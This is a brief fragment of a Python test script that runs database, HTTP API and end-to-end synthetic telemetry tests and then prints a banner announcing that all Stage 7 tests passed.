    run_database_persistence_and_idempotency_tests()
    run_http_api_integration_tests()
    run_e2e_synthetic_telemetry_extraction_test()

    print("=================================================================")
    print("ALL STAGE 7 UNIT, DATABASE, API, AND E2E TESTS PASSED FLAWLESSLY.")
    print("=================================================================")

